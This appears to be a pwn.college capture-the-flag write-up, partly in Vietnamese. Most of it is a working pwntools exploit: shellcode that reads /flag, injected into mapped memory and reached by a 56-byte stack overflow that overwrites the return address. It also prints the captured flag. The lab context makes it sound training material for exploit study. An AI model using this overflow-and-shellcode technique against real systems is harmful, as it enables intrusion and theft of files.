---
title: "UntitledHijack to (Mapped) Shellcode (hard)"
date: 2026-12-26
categories: [pwn.college]
tags: [pwn]
ctf:
difficulty: ""
points: 0
status: solved
---

---

##  Hướng khai thác & Exploit

### Attack Plan
1. Inject assembly code to stdin at 0x2559e000
2. find saved rbp address  
3. ![Pasted image 20261226232310](/assets/img/posts/untitledhijack-to-mapped-shellcode-hard/pasted-image-20261226232310.png) 
4. find address of input -> and the func is "read" -> address of start buffer save in rsi register![Pasted image 20261226232719](/assets/img/posts/untitledhijack-to-mapped-shellcode-hard/pasted-image-20261226232719.png)
5. ![Pasted image 20261226232912](/assets/img/posts/untitledhijack-to-mapped-shellcode-hard/pasted-image-20261226232912.png)
### Payload 

```python
#!/usr/bin/env python3
from pwn import *
from time import sleep
  
context(arch="amd64", os="linux", log_level="info")
  
shellcode = asm(""".intel_syntax noprefix
.global _start
  
_start:
    xor rax, rax
    push rax
    mov dword ptr [rsp], 0x616c662f
    mov byte ptr [rsp+4], 0x67
    push 2
    pop rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    syscall
  
    mov r11, rax
  
    xor rax, rax    
    mov rdi, r11
    mov rsi, rsp
    xor rdx, rdx
    mov dh, 4
    syscall
  
    mov r11, rax
  
    push 1
    pop rax
    push 1
    pop rdi
    mov rsi, rsp
    mov rdx, r11
    syscall
  
""")
  
challenge_path = "/challenge/binary-exploitation-hijack-to-mmap-shellcode"
p = process(challenge_path)
  
p.send(shellcode)
  
sleep(0.5)
  
p.sendafter(b" continue!", "\n")
  
payload = b"a" * 56 + p64(0x2559e000)
  
p.sendafter(b"Send your payload (up to 4096 bytes)!",payload)
  
p.interactive()
```

---

## Flag

> **Flag**
>
> pwn.college{sX8_d--CoiZtP2DoN3Hw080fui4.dBjMzwCOxAzN3EzW}
{: .prompt-tip }

---

## -

- **notes:**
  - 
    ```nasm
    .intel_syntax noprefix
	.global _start
	  
	_start:
	    xor rax, rax
	    push rax
	    mov dword ptr [rsp], 0x616c662f
	    mov byte ptr [rsp+4], 0x67
	    push 2
	    pop rax
	    mov rdi, rsp
	    xor rsi, rsi
	    xor rdx, rdx
	    syscall
	  
	    mov r11, rax
	  
	    xor rax, rax    
	    mov rdi, r11
	    mov rsi, rsp
	    xor rdx, rdx
	    mov dh, 4
	    syscall
	  
	    mov r11, rax
	  
	    push 1
	    pop rax
	    push 1
	    pop rdi
	    mov rsi, rsp
	    mov rdx, r11
	    syscall
    ```
Tương đương với :

```python
asm(shellcraft.cat('/flag'))
```
